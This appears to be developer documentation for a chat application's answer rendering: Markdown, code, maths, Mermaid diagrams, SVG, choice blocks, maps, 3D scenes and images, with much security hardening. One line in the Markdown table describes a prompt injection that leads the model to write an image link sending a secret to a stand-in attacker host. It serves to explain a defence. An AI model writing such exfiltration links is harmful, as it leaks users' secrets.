# Rendering answers

What an answer can hold besides plain text, and how each part is drawn. The model writes Markdown; a few fenced
blocks (```mermaid, ```math, ```svg, ```choices, ```map, ```scene, ```image) are shown as something other than code.
They are text conventions, never tools: the terminal stays the model's only tool (see [run-command.md](run-command.md)).
The system prompt (`prompts` domain, see [system-prompt.md](system-prompt.md)) tells the model when to write each one,
and the evals measure it (see [evals.md](evals.md)). Front details (controllers, templates, Live re-renders):
[architecture/front.md](architecture/front.md).

A block is shown only once its bubble is **final**, and only at the top level (not nested in a list) and closed. A block
the page cannot read stays the code it is, under a short note: a mistake of the model is seen, never half-understood.

## Markdown basics

Answers, questions and tool arguments go through `markdown_to_html` (twig/markdown-extra, league/commonmark), configured
in `config/packages/twig_extra.yaml`: raw HTML is escaped (`html_input: escape`), `javascript:` links are refused.

| Element | How it is shown |
|---|---|
| Tables | GitHub tables only (`App\Markdown\MarkdownTablesExtension`), wrapped in a focusable, named `.table-responsive` region that scrolls on its own. Never `GithubFlavoredMarkdownExtension`: its single-tilde strikethrough would strike "~5 MB and ~3 MB" |
| Links | Every link with a host gets `rel="nofollow noopener noreferrer"` (`ExternalLinksExtension`), and its host is written after it in plain text, `(example.org)`, in ASCII (punycode): a link's text can hide where it leads and a phone has no hover. Relative links, anchors and `mailto:` are left alone |
| `![alt](url)` | **Never an `<img>`**: a link marked by an image icon (`ImagesAsLinksExtension`, `ImageLinkRenderer`). The model reads the user's files, so a prompt injection could make it write `![](https://attacker/?d=<secret>)`. An image is shown only through an ```image block |
| Titles | Markdown link titles become Bootstrap tooltips (`TooltipTitlesExtension`), never a `title` attribute |
| Containers | Every `.markdown` container is `data-turbo-prefetch="false"`: Turbo would otherwise prefetch a link the model wrote on hover. A new container rendering Markdown needs it too |

The copy button copies the stored Markdown, without the added hosts. Reference-style links do not resolve across the
segments a server block cuts out (see [technical-debt.md](technical-debt.md)).

## Code

```php
echo strlen('Ernest');
```

Highlighted on the server by tempest/highlight (`App\Markdown\CodeHighlightExtension`, `HighlightedCodeBlockRenderer`),
identical live and on reload, in `<pre data-lang class="notranslate">`.

- **Code is always shown exactly as written**: never tempest's `HighlightExtension`, whose markers (`{:class:x:}`,
  `{_ _}`, `{+ +}`…) would let the model put any class on code or hide parts of it. Every language is wrapped in
  `LanguageWithoutMarkers`, and the renderer keeps the highlighted HTML only if it is the source text inside `hl-*`
  spans; otherwise plain escaped text. `CodeHighlightExtensionTest` guards it.
- A fenced block of more than 3 lines gets line numbers: a CSS counter in `.line::before`, never part of the text (a
  selection or the copy button does not take them).
- Only a ```shell block runs in the terminal; a ```bash or ```sh block is an example shown to the user
  ([run-command.md](run-command.md)). A `run_command` call is shown as a ```bash block under the tool's name
  (`ShellCommandExtension`, filters `shell_command`, `code_fence`, `fenced_code`).

## Maths

Unicode first, written as text: `12 × 7 = 84`, `x²`, `√2`, `½`, `≤`, `π`. Only when Unicode is not enough (stacked
fraction, sum, matrix, system), LaTeX in a ```math block, on its own lines:

````markdown
```math
\begin{pmatrix} 1 & 2 \\ 3 & 4 \end{pmatrix}
```
````

- There is **no inline formula**: `$…$`, `$$…$$`, `\(…\)` and `\[…\]` are plain text, never rendered (a lone `$` is an
  amount). Inside a code block, Markdown never touches the LaTeX.
- `FormulaBlock` (a `BrowserBlock`): the server shows the block as code, `math_controller.js` replaces it with
  `katex.render()` (display mode, MathML; KaTeX from the importmap, fetched only on a page that shows a formula) in a
  `.math-block` that scrolls horizontally. `trust: false`, `maxSize: 20`, `maxExpand: 100`: the formula is the model's
  text.
- A formula KaTeX cannot read keeps its skeleton with a "could not be drawn" note, its code under "Show the code".

## Diagrams (Mermaid)

````markdown
```mermaid
flowchart LR
  Evaporation --> Condensation --> Precipitation --> Evaporation
```
````

- `DiagramBlock` (a `BrowserBlock`, ```mermaid or `~~~mermaid`, any case), drawn by `diagram_controller.js` in the
  browser. Mermaid is a single-file build committed in `assets/lib/mermaid-<version>/` (`DiagramBlock::LIBRARY`),
  outside the importmap, loaded as a classic `<script>` only when a diagram is drawn (allowed by the CSP's
  `'strict-dynamic'`).
- `securityLevel: 'stricter'` (Mermaid refuses every absolute address: links, a flowchart's `img:` node),
  `suppressErrorRendering`, one render at a time, no plugin; theme `base` fed with the
  Bootstrap theme's computed colours (the text of boxes, edge labels and group titles too, which Mermaid would
  otherwise derive through CSS relative colours).
- Mermaid draws labels as SVG text only: no HTML, no stylesheet, no click callback, and a tag it does not draw (`<img>`,
  `<span>`…) is shown as written; only `<br>`, `<b>`, `<strong>`, `<i>` and `<em>` are read. Its security keys cannot be
  set by the diagram's own configuration.
- A drawing holds nothing to follow: `insert()`, the only way a drawing enters the page, replaces each link with a
  plain group (a span inside a text). Why: [security.md](security.md), "Model output in the page".
- The drawing is itself the button that enlarges it in the shared `#enlarge-modal`; "Show the code" under it. A wide
  `flowchart LR` is small on a phone: enlarging it is the answer.
- `slow()` is true: the drawn answer is `data-live-ignore` (by the message id), so Live re-renders never redraw it.
- Unreadable: the skeleton stays, still, with a note, the code under "Show the code".

## Figures (SVG)

For geometry or a drawing with exact measures (LaTeX cannot draw, Mermaid has no coordinates):

````markdown
```svg
<svg viewBox="0 0 200 120" xmlns="http://www.w3.org/2000/svg">
  <title>Two parallel lines cut by a transversal</title>
  <line x1="10" y1="30" x2="190" y2="30" stroke="black"/>
  <line x1="10" y1="90" x2="190" y2="90" stroke="black"/>
  <line x1="50" y1="110" x2="150" y2="10" stroke="black"/>
</svg>
```
````

`FigureBlock` (a `ServerBlock`) parses it with `\Dom\XMLDocument` (`LIBXML_NONET`, root `svg`, 64 KB at most,
`FigureBlock::MAX_BYTES`) and `chat/_figure.html.twig` shows it as an `<img>` whose source is a
`data:image/svg+xml` URI, on a white ground, its `<title>` as alt text. **Nothing runs and nothing loads**: an SVG shown
as an image runs no script and fetches nothing (CSP `img-src data:`). The image is the button that shows it full
screen. Unreadable: the code under a note.

## Choices

A question, then its answers in a ```choices block:

````markdown
Which unit do you want the result in?

```choices
- Metres
- Kilometres
...
```
````

| Line | Meaning |
|---|---|
| `- answer` | One answer (radio buttons; a button each when the message holds a single one-answer question) |
| `[ ] answer` | Several answers (check boxes); `- [ ]` and `[x]` are read too |
| `...` (or `…`) | The user may type an answer of their own; alone, a free answer only |

- `App\Markdown\Block\Choices` parses it: any other line, more than 12 options (`MAX_OPTIONS`) or one over 300
  characters (`MAX_OPTION_LENGTH`) and the block stays code. The question is the Markdown just above the block
  (formulas, diagrams, figures allowed), never inside it.
- Rendered by the Live Component `ChoicesForm` once the bubble is final. Used for clarifying questions and quizzes
  alike (a quiz: one block per question, the right answer never shown).
- Each question is grouped with its wording (`ChoicesForm::getGroups()`; for the first one, the last paragraph before
  it: `TextSegments::beforeWording()`) on a band (`.chat-question`) of two colors in turn, the theme's info and warning
  subtle pairs, the same rule for every theme. They alternate over the whole conversation
  (`ConversationView::getQuestionsBefore()`), whether an answer asks several questions or one.
- The first question waiting for an answer carries `data-follow-stop`, its skeleton already while it is written: the
  page stops following there (`follow_controller.js`).
- **The answer is the next user message**, a plain text every model reads (`1. No` / `2. x = 4`): a new turn, never a
  blocked worker. It is also kept in that message's metadata under `harness_answers` (`App\Chat\ChoiceAnswers`), so the
  questions show the ticked answers afterwards; an option out of range or a forged answer is dropped.

## Maps

````markdown
```map
title: The Rhône, from the Alps to the sea
frame: France
point: Lyon | where the Saône joins it
point: Camargue (43.55, 4.55)
line: Geneva, Lyon, Avignon (43.95, 4.81), Arles (43.68, 4.63) | the Rhône
arrow: Marseille, Lyon
area: (45, 5), (46, 6), (44, 7) | an area drawn by its corners
highlight: Switzerland, Rhône | coloured
```
````

| Key | Value |
|---|---|
| `title:` | The map's title (caption, alt text, what is read aloud) |
| `frame:` | A country, region, continent, several places, or `world` (`monde`); without it, what the annotations cover |
| `point:` | One place and an optional note after `\|`; its commas belong to its name |
| `line:` / `arrow:` | Places in order, a caption after `\|`; `arrow:` adds an arrowhead (a journey, a migration) |
| `area:` | Three corners or more |
| `highlight:` | Countries, regions, seas, ranges, rivers… coloured |

Keys are English whatever the language; a `- ` marker is tolerated. Limits (`App\Map\MapRequest`): 16 KB, 40 points,
12 shapes (lines, arrows, areas, highlights), 100 places per line, 30 highlighted places in all (each is drawn at full
resolution).

**Places.** A name is looked up in the atlas (`App\Map\Gazetteer`: accents and generic words ignored; countries before
regions, seas, landforms, cities, lakes, rivers, provinces, peaks; the frame decides between namesakes), plus
`Gazetteer::ALIASES` for common country names Natural Earth lacks (« Chine », « RDC », "United States"). In a
`highlight:` line, a name of two kinds takes the kind most places of its line are. What the atlas lacks (any town but
national capitals, natural regions, sites) is written `Name (lat, lon)`; a name given once with its coordinates keeps
them for the whole block.

**Drawing.** `MapBlock` (a `ServerBlock`) → `App\Map\MapRenderer`: Mercator, Equal Earth for the world or near the
poles; scale 1:10m, 1:50m or 1:110m picked from the span (`Scale::forSpan()`); provinces only for framed or highlighted
countries; labels placed without overlap (`Labels`); a scale bar on Mercator. The background is **Natural Earth
embedded** in `data/natural-earth/` (preprocessed and committed, release pinned and checked by SHA-256, rebuilt by
`bin/console app:maps:build`), never tiles nor anything from a third party. `chat/_map.html.twig` shows it as a `data:`
image like a figure, with a numbered HTML legend, the places not found named under it (the map is drawn without them),
the "Natural Earth" credit and "Show the code"; the map is the button that shows it full screen with its legend. Current
borders only.

**Cache.** Each drawn map is kept a day in `maps.cache` (Valkey) by atlas release, `MapRenderer::VERSION`, locale and
code. **Raise `MapRenderer::VERSION` when a change alters how a map looks.**

**Guard.** A map that cannot be drawn as written (unreadable, or places not found) is sent back to the model once by the
guard `UndrawableMaps`, with every line at fault and why (`MapRequest::problems()`, `MapFault`); it is never redrawn
leniently.

**Limits.**
- Natural Earth (release 5.1.2) has about 7 300 cities: the prompt asks for coordinates for any city that is not a
  country's capital; a name given once with its coordinates keeps them in the whole block.
- Its seas are coarse areas made to place a name: a highlighted sea overflows onto the coast (it is drawn under the
  land, half transparent), and the Mediterranean covers only what is not a secondary sea.
- A river whose sections carry unrelated names is highlighted only in part (the Dutch Rhine).
- Provinces are grouped into regions for 46 countries only (not Brazil's five regions: the model colours them state by
  state); some countries have only an official name, so their usual names are added by hand (`Gazetteer::ALIASES`).
- A frame across the antimeridian (Pacific, Alaska–Siberia) is not handled.
- Label widths are estimated without the font's metrics: labels may overlap.

## 3D scenes

For something that moves or is understood in volume (a mechanism, orbits, a molecule, a solid):

````markdown
```scene
title: The Earth and the Moon (distances reduced)
sphere: Earth | size 2 | color primary | tilt 23 | spin 4
sphere: Moon | size 0.5 | color lightgray | orbit Earth 6 | period 12
box: Piston | size 1, 0.8, 1 | at 0, 3 + sin(t), 0
```
````

- An optional `title:`, then one object per line: `shape: label | option value | …` (`-` for no label).
- **Shapes** (`App\Scene\SceneShape`): `sphere`, `box`, `cylinder`, `cone` (`sides n` for a prism or pyramid), `tube`
  (`through x, y, z; …`), `line`, `arrow` (`from` / `to`), `point`.
- **Options** (`SceneRequest::OPTIONS`): `at`, `size`, `sides`, `color` (a theme colour such as `primary`, else a CSS
  name or `#rrggbb`), `opacity`, `rotate` (degrees), `tilt`, `orbit name radius`, `plane` (`xz`, `xy`, `yz`), `period`,
  `spin`, `ring inner, outer`, `glow`, `from`, `to`, `through`, `on name`, `during start, end, repetition`. An option a shape has no use for is ignored.
- **Formulas of `t`**: every number of `at`, `rotate`, `from`, `to`, `size` (not a tube's: its
  radius is in its geometry) and `opacity` may be a formula of the time in seconds
  (`App\Scene\Formula`: `+ - * / ^`, parentheses, `pi`, `sin`, `cos`, `tan`, `asin`, `acos`, `atan`, `sqrt`, `abs`,
  `min`, `max`; 200 characters). A constant one is computed there: a size of `1-1` is refused as `0` is. The same grammar is computed in the browser by `assets/scene/formula.js`, parsed into
  closures, **never `eval`**.
- **Orbits and carriers**: `orbit` turns around a named object; `on` hangs the object on a carrier (its `at`, `rotate`,
  `from`, `to` read in the carrier's frame, following its motion and spin: jointed arms, parts on a shaft). Never
  itself, never a loop, never both on one object.
- **Brief objects**: `during 2, 2.5, 6` makes an object exist from 2 s to 2.5 s, then again every 6 s (once without the
  third number). It fades and swells in and out by itself (`FADE` in `assets/scene/scene.js`), with its label, its light
  and what it carries. A repetition under 0.34 s is refused (`MIN_REPETITION`: three flashes a second at most, WCAG
  2.3.1). An `opacity` or a `size` formula hides the object, its label and its light at 0, not what it carries; the
  browser keeps an opacity between 0 and 1 and a size above 0. A scene whose glowing objects all vanish at times keeps
  its daylight.
- Limits (`SceneRequest`): 16 KB, 80 objects, 50 tube points, 80-character names (a name cited by `orbit` or `on` is
  cut the same way), numbers up to 10 000 in absolute value, formulas' literals included (`MAX_NUMBER`: past it, INF
  could not be carried as JSON). In the browser, a formula that gives no number (`1/0`, `sqrt(-1)`) counts as 0.

**Drawing.** `SceneBlock` (a `ServerBlock`) reads the block on the server; `chat/_scene.html.twig` gives the scene as
JSON (`SceneRequest::jsonSerialize()`) to `scene_controller.js`, which draws it with **three.js** (importmap) from that
JSON, never from the model's text. In the bubble the scene is **a still picture** (drawn once, kept as an `<img>`, the
WebGL context given back: a thread may hold many scenes). "Play" (only when something moves, `SceneRequest::$animated`)
animates it until "Pause"; it never moves by itself. The stage is the button that opens it **full screen**: one live
drawing that turns and zooms (OrbitControls, arrow keys, + and −, on-screen buttons); gestures work only there. The
camera is placed by `assets/scene/scene.js` (every shape fits over 12 s of motion, while it exists), never by the model. Colours follow
the theme; labels are HTML. Text alternative: the title, the labels as a list, "Show the code". Without WebGL, a note.

**Guard.** An unreadable scene is sent back once by `UndrawableScenes`, every line at fault at once. So is a `ring` that
stays inside its own opaque sphere of fixed size (`SceneFault::HiddenRing`): it would be drawn but never seen. The system prompt
states general rules only, never a rule about one subject.

**Limits.**
- Labels do not avoid each other (the list under the scene gives them all).
- The framing covers the first 12 seconds of motion: a slower motion may leave the frame.
- The flash limit covers `during` only: a fast `opacity` or `size` formula (`sin(40*t)`) can still flicker, once "Play" is
  pressed.
- No 3D models: general shapes only (an animal stays an assembly of shapes).
- WebGL is required (without it, a note and the code).
- Only the first 8 `glow` objects light the scene (`MAX_LIGHTS` in `assets/scene/scene.js`): each light weighs on every
  shader, and a phone's GPU may not compile 80 of them. The others still shine.
- three.js comes from jsDelivr through the importmap (minified by jsDelivr, not the file three.js publishes).

## Images

````markdown
```image
subject: Eiffel Tower
caption: The second floor is 116 m high
```
````

`App\Image\ImageRequest`: exactly one of `subject:` or `file:`, an optional `caption:` (2 KB, 300 characters per value; a
`- ` marker tolerated). Anything else: the code under a note. `ImageBlock` (a `ServerBlock`) and
`chat/_image.html.twig` show it.

- **`file: path`**: an image of the workspace, as the model sees its path (`/work/` and `./` stripped), served as it is
  now through the route `chat_file_preview` (same access check, content-sniffed types, **never SVG**).
- **`subject: Title`**: the exact title of a Wikipedia article. Its photos are those of its **Wikipedia article and
  Wikidata item** (P18), in the reader's language else English (`App\Image\WikipediaImages`): the article's lead image
  first, Commons' Featured pictures and Quality images first in each group; free licences only (public domain, CC0,
  CC BY, CC BY-SA), JPEG/WebP/TIFF of 300 px or more, 50 at most (`MAX_PHOTOS`). Never a search of all of Commons.
- **Looked up by the worker at the end of the turn** (`App\Image\BankImages::prepare()`, 6 subjects per turn at most,
  stored in `bank_image`), never while a page renders: until then the block says the photos are coming, and with none
  found it says so. A subject Wikimedia refused or did not answer is queued again a few minutes later
  (`BankImagesRequested`, transport `background`).
- **Wikimedia's rate limit**: every request to Wikipedia and Wikidata (photos and the `wikipedia` command) goes through
  the scoped client `wikimedia.client`, decorated by `WikimediaRateLimitedClient` (limiter `wikimedia` in
  `config/packages/rate_limiter.yaml`, a configured token bucket; a 429 is waited out, then given up).
- **The browser loads the thumbnails from Wikimedia** (`WikipediaImages::THUMBNAIL_HOSTS`: `thumb.wikimedia.org`,
  `upload.wikimedia.org`, allowed in the CSP `img-src`), `referrerpolicy="no-referrer"`, `loading="lazy"`; every other
  host is refused. **Photos are never shown to the model.**
- Several photos make a Bootstrap carousel that **never moves by itself**, Previous/Next under it, each photo in one 4:3
  frame with its credit (author cut at `ARTIST_LENGTH`, licence, a "source" link). The active photo is the button that
  shows it full screen. The figure is `data-live-ignore`: a re-render keeps the slide the user went to.

## The shared interface: `AnswerBlock`

Every fenced block shown as something other than code is one class implementing `App\Markdown\Block\AnswerBlock`:

| Method | Role |
|---|---|
| `language()` | The info string, lower case (`map`) |
| `spoken(string $code)` | What a listener hears instead of the block (below) |
| `placeholder(string $code)` | The skeleton it keeps while pending: a `Placeholder` (label, width/height ratio, lines, max width), estimated from the code so far |

Two kinds:

| Kind | Blocks | How it is shown |
|---|---|---|
| `BrowserBlock` | `DiagramBlock` (mermaid), `FormulaBlock` (math) | The server leaves the code (`<pre data-lang>`); a Stimulus controller (`controller()`, `assets()`, `template()`) draws it once the bubble is final. `slow()` picks `data-live-ignore` over `data-skip-morph` |
| `ServerBlock` | `FigureBlock` (svg), `ChoicesBlock`, `MapBlock`, `ImageBlock`, `SceneBlock` | `TextSegments` cuts it out of the answer; `read()` returns what its `template()` shows (null: leave the code); `chat/_segments.html.twig` renders it with `segment`, `id` and `conversationId` |

- **`AnswerBlocks` is the only list of block types** (found by the tag `app.answer_block`), used by
  `HighlightedCodeBlockRenderer`, `TextSegments`, `SpokenText` and Twig (`AnswerBlocksExtension`: `drawn_in_browser()`,
  `drawing_attributes()`). Never a new `in()`, `has_*()` or `match` on languages elsewhere.
- **`TextSegments`**: `of()` cuts a final answer into Markdown and blocks; `whileWriting()` makes every top-level block
  of a known language, closed or not, a pending segment, **never read** while the turn runs (no map drawn, no database
  query at each re-render); `codesOf($markdown, $language)` gives a language's codes without reading them (the worker
  uses it for ```image subjects, the guards for maps and scenes); `questions()` the ```choices blocks.
- **Skeletons**: a pending segment is shown by `chat/_pending_block.html.twig`, a Bootstrap `placeholder-glow` about the
  size of the block, so the bubble grows once instead of at every line. It is busy (`aria-busy`) and named for screen
  readers (`chat.pending.<name>`). **The model's text is never hidden**: its code is under "Show the code", a
  `<details>` that grows as it is written and stays open across re-renders. A `BrowserBlock` the browser cannot draw
  keeps its skeleton, still, with a note (`assets/answer/pending.js`): no jump.
- A server block's code ("Show the code", or the code shown instead) goes through the Twig filter `fenced_code`, never a
  hand-written fence (it picks a fence the code cannot close).

### Adding a block

1. Choose the kind: drawn by the browser (`BrowserBlock`) or read and shown by the server (`ServerBlock`). Prefer the
   server when the block can be read there: it is checked once, testable, and can be guarded.
2. Write the class in `src/Markdown/Block/` implementing it, with `language()`, `spoken()` and `placeholder()`. It is
   tagged automatically (`#[AutoconfigureTag]` on the interface). Text from the model is read with `mb_*`/`preg_*`,
   never `u()`. An unreadable block must stay code (`read()` returns null, or a view that says so).
3. Write its template (`templates/chat/_<name>.html.twig`) or its Stimulus controller (lazy, `/* stimulusFetch:
   'lazy' */`). Nothing loaded from a third party; images as `data:` URIs or from the allowed hosts only. Follow
   [architecture/front.md](architecture/front.md) (mobile first, Bootstrap, accessibility).
4. Add the translations, en + fr: the interface texts, `chat.pending.<name>`, `speech.<name>`.
5. Add a line to the system prompt (`prompts` domain, en + fr) saying when to write it, in general terms.
6. Add it to `tests/Markdown/Blocks.php` (`AnswerBlocksTest` checks that list against the container) and test its
   reading and rendering like a caller.
7. If the model often writes it wrong, add a guard in `src/Chat/Guard/` that sends it back once, like `UndrawableMaps`
   (see [architecture/worker.md](architecture/worker.md)).
8. Add an eval phrase (`answer_<name>`) and a `.feature` measuring when the model writes it and when it does not
   ([evals.md](evals.md)), and run it before and after the prompt line.

## Read aloud

The read-aloud button of a bubble reads its last text (see [voice.md](voice.md)). `App\Voice\SpokenText` turns the
Markdown into sentences: what does not read becomes a short translated sentence (`speech.code`, `speech.table`), and
each answer block says what it is through `spoken()`:

| Block | Heard |
|---|---|
| ```math | `speech.formula` ("The formula is on the screen.") |
| ```mermaid | `speech.diagram` |
| ```svg | `speech.figure` |
| ```choices | `speech.choices` with its options |
| ```map | `speech.map` with its title |
| ```scene | `speech.scene` with its title |
| ```image | `speech.image` with its caption, else its subject |

Unicode maths and amounts are read as written. The text is cut into chunks of whole sentences of about 300 characters
(`SpokenText::CHUNK`). **Raise `SpokenText::VERSION` when a change alters what a bubble is read as**: the browser keeps
each chunk a day under a URL carrying it.
